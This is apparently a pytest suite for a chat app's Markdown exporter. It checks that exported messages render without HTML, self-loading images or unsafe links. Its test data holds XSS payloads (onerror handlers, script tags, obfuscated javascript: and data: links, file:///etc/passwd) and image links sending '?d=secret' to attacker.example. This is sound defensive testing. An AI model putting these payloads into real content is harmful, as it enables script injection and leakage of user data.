"""Markdown exports are inert: whatever a message, system prompt or summary contains, the
exported file renders without HTML, self-loading images or javascript:/data: links, and
code and ordinary text still look as written.

Checked with a real CommonMark renderer (markdown-it-py) set up like the least careful
viewer: raw HTML on, tables on, and its own link filter off."""

from __future__ import annotations

import html
import random
import re
import signal

import pytest
from markdown_it import MarkdownIt

from amoeba.db import DB
from amoeba.exporters import _inert, export_markdown


@pytest.fixture(autouse=True)
def time_limit():
    """Fail any test in this file that runs longer than 10 seconds.

    Yields:
        Nothing; the test runs while the alarm is set.
    """
    def stop(*_):
        """End the test when the alarm goes off.

        Args:
            *_: The signal handler's arguments.

        Raises:
            TimeoutError: Always.
        """
        raise TimeoutError("took too long")
    old = signal.signal(signal.SIGALRM, stop)
    signal.alarm(10)
    yield
    signal.alarm(0)
    signal.signal(signal.SIGALRM, old)


def render(markdown: str) -> str:
    """Render Markdown as the least careful viewer would: raw HTML, tables and any link allowed.

    Args:
        markdown: The Markdown.

    Returns:
        The HTML.
    """
    md = MarkdownIt("commonmark", {"html": True}).enable("table")
    md.validateLink = lambda url: True          # a viewer that allows any link
    return md.render(markdown)


ALLOWED_TAGS = {"p", "code", "pre", "em", "strong", "a", "h1", "h2", "h3", "h4", "h5", "h6",
                "ul", "ol", "li", "blockquote", "hr", "br", "table", "thead", "tbody", "tr",
                "th", "td"}


def assert_inert(markdown: str) -> str:
    """Check that Markdown made inert renders only safe HTML.

    Args:
        markdown: The Markdown, before _inert.

    Returns:
        The rendered HTML.
    """
    return check_html(render(_inert(markdown)), markdown)


def check_html(out: str, markdown: str = "") -> str:
    """No tags or attributes but those Markdown itself makes, and only safe link targets.

    Args:
        out: The rendered HTML.
        markdown: The Markdown it came from, for the failure message.

    Returns:
        out.
    """
    tags = {t.lower() for t in re.findall(r"<\s*/?\s*([a-zA-Z][\w-]*)", out)}
    assert tags <= ALLOWED_TAGS, (markdown, out)
    assert "<!--" not in out and "<?" not in out and "<!" not in out, (markdown, out)
    for inside in re.findall(r"<[a-zA-Z][\w-]*([^>]*)>", out):     # attributes of real tags
        for attr in re.findall(r'([a-zA-Z-]+)=', re.sub(r'"[^"]*"', '""', inside)):
            assert attr in ("href", "class", "title", "style", "start"), (markdown, out)
    for href in re.findall(r'href="([^"]*)"', out):
        target = "".join(c for c in html.unescape(href) if c > " ").lower()
        scheme = re.match(r"[a-z][a-z0-9+.-]*:", target)
        assert not scheme or scheme.group() in ("http:", "https:", "mailto:"), (markdown, out)
    return out


def text_of(out: str) -> str:
    """Get the visible text of rendered HTML.

    Args:
        out: The HTML.

    Returns:
        The text without tags, entities decoded.
    """
    return html.unescape(re.sub(r"<[^>]+>", "", out))


@pytest.mark.parametrize("attack", [
    "<img src=x onerror=alert(1)>",
    "<script>alert(1)</script>",
    "hi <iframe src=//x></iframe>",
    "<!-- hidden --> text",
    "<details open ontoggle=alert(1)>",
    "<a href=javascript:alert(1)>x</a>",
    "<svg/onload=alert(1)>",
    "x `y\n# heading <img src=x onerror=1>`",                 # a span can't cross a block
    "x `\ny` <img src=x onerror=1>` z",                       # nor pair with an earlier line
    "| a | `b|<img src=x onerror=1>` |\n|---|---|\n| c | d |",  # nor cross a table cell
    "\\`<img src=x onerror=1>`",                                # an escaped backtick
    "``` a`b\n<img src=x onerror=1>\n```",                      # not a fence in CommonMark
    "> ```\n> <img src=x onerror=1>\n> ```",                    # a fence after a quote mark
    "- ```\n  <img src=x onerror=1>\n  ```",
    "    <img src=x onerror=1>",
    "<http://example.com>",
    "<javascript:alert(1)>",
])
def test_raw_html_never_renders(attack):
    """Raw HTML in any position, code-span tricks included, never renders as HTML."""
    assert_inert(attack)


@pytest.mark.parametrize("image", [
    "![x](https://attacker.example/?d=secret)",
    "![x][r]\n\n[r]: https://attacker.example/?d=secret",
    "[![x](https://a.example/i.png)](https://b.example)",
])
def test_images_become_links(image):
    """Images become links, so nothing loads when the file is opened."""
    out = assert_inert(image)
    assert "<img" not in out and "<a href=" in out


@pytest.mark.parametrize("link", [
    "[x](javascript:alert(1))",
    "[x](JaVaScRiPt:alert(1))",
    "[x]( javascript:alert(1))",
    "[x](<javascript:alert(1)>)",
    "[x](\njavascript:alert(1))",
    "[x](java&#115;cript:alert(1))",
    "[x](&#106;avascript:alert(1))",
    "[x](&#9;javascript:alert(1))",
    "[x](" + "&#9;" * 300 + "javascript:alert(1))",            # past what is read
    "[x](javascript&colon;alert(1))",
    "[x](java\\script:alert(1))",
    "[x](vbscript:msgbox(1))",
    "[x](data:text/html,<script>alert(1)</script>)",
    "[x](file:///etc/passwd)",
    "[x][r]\n\n[r]: javascript:alert(1)",
    "[x][r]\n\n[r]:\n  javascript:alert(1)",
    '[x][r]\n\n[r]: <javascript:alert(1)> "t"',
])
def test_unsafe_link_targets_are_not_links(link):
    """Links to javascript:, data: and other unsafe targets, however disguised, aren't links."""
    assert "href" not in assert_inert(link)


@pytest.mark.parametrize("link, href", [
    ("[x](https://example.com/a?b=1&c=2)", "https://example.com/a?b=1&amp;c=2"),
    ("[x](http://example.com)", "http://example.com"),
    ("[x](mailto:me@example.com)", "mailto:me@example.com"),
    ("[x](#section)", "#section"),
    ("[x](docs/a.md)", "docs/a.md"),
    ("[x](docs/a:b.md)", "docs/a:b.md"),
    ("[x][r]\n\n[r]: https://example.com", "https://example.com"),
])
def test_safe_links_still_work(link, href):
    """http(s), mailto and relative links still work."""
    assert f'href="{href}"' in assert_inert(link)


def test_fuzzed_markdown_never_renders_html():
    """Random Markdown made of tricky pieces never renders unsafe HTML."""
    pieces = ["`", "``", "```", "~~~", "\\", "\n", "\n\n", " ", "    ", "|", "> ", "- ", "1. ",
              "#", "*", "_", "a", "<", "&", "\t", "!", "[", "]", "(", ")", "](", "]:", "[x]",
              "<img src=x onerror=alert(1)>", "<script>", "<!--", "<a href=", "<b>",
              "javascript:alert(1)", "&#106;", "&#9;", "&colon;", "data:text/html,x",
              "<http://x>", "<javascript:x>", "|---|", "https://x.example"]
    rng = random.Random(1234)
    for _ in range(4000):
        assert_inert("".join(rng.choice(pieces) for _ in range(rng.randint(1, 40))))


def test_prose_looks_the_same():
    """Ordinary prose with <, & and * looks the same after being made inert."""
    text = "a < b & c > d, **bold** and *it*, C:\\Users\\me, 5 * 3, x_y_z, AT&T"
    assert text_of(assert_inert(text)) == text_of(render(text))


def test_code_blocks_keep_their_text_exactly():
    """Code blocks keep their text exactly."""
    code = "if a<b and c>d:\n    print('<b>&amp;</b>', `x`)\n\n```nested```"
    out = assert_inert(f"Look:\n```python\n{code}\n```\nafter")
    block = re.search(r'<pre><code class="language-python">(.*?)</code></pre>', out, re.S)
    assert html.unescape(block.group(1)) == code + "\n"
    assert "after" in out


def test_inline_code_keeps_its_text():
    """Inline code keeps its text."""
    out = assert_inert("use `Vec<T>` or ``a ` b`` here")
    assert "<code>Vec&lt;T&gt;</code>" in out and "<code>a ` b</code>" in out


def test_odd_fences_become_plain_ones():
    """Tilde, unclosed, indented and odd fences become plain ``` fences."""
    assert _inert("~~~js\n<x>\n~~~") == "```js\n<x>\n```"
    assert _inert("```\nnever closed <x>") == "```\nnever closed <x>\n```"
    assert _inert("1. step\n   ```bash\n   ls <dir>\n   ```") == "1. step\n```bash\nls <dir>\n```"
    assert _inert("```py <script>\nx\n```") == "```py\nx\n```"
    assert _inert("````\n```\nx\n````").startswith("````\n```\nx\n````")


def test_hostile_sizes_finish_quickly():
    """Huge hostile inputs are made inert without hanging."""
    n = 50_000
    for text in ["`" * n, "` " * n, "](" * n, "]:" * n, "](" + " " * n, "<" * n,
                 "`a|" * n, "".join("`" * k + " " for k in range(1, 600)) * 2,
                 "```\n" * n, "\\`" * n, "![" * n, "&#9;" * n]:
        _inert(text)


def test_markdown_export_is_inert(tmp_path):
    """A whole Markdown export of a hostile chat renders only safe HTML."""
    db = DB(tmp_path / "chat.db")
    chat = db.create_chat("t", system_prompt="be <b>bold</b>")
    db.add_message(chat, "user", "<img src=x onerror=alert(1)>")
    db.add_message(chat, "assistant", "![s](https://attacker.example/?q=secret)\n"
                                      "```html\n<b>kept</b>\n```")
    db.set_summary(chat, "earlier: <script>alert(1)</script>", 0)
    export_markdown(db, [chat], tmp_path / "out")
    md = next((tmp_path / "out").glob("*.md")).read_text()
    out = check_html(render(md), md)
    assert "&lt;b&gt;kept&lt;/b&gt;" in out                  # the code block, as written
    assert 'href="https://attacker.example/?q=secret"' in out  # a link, not an image
    db.close()
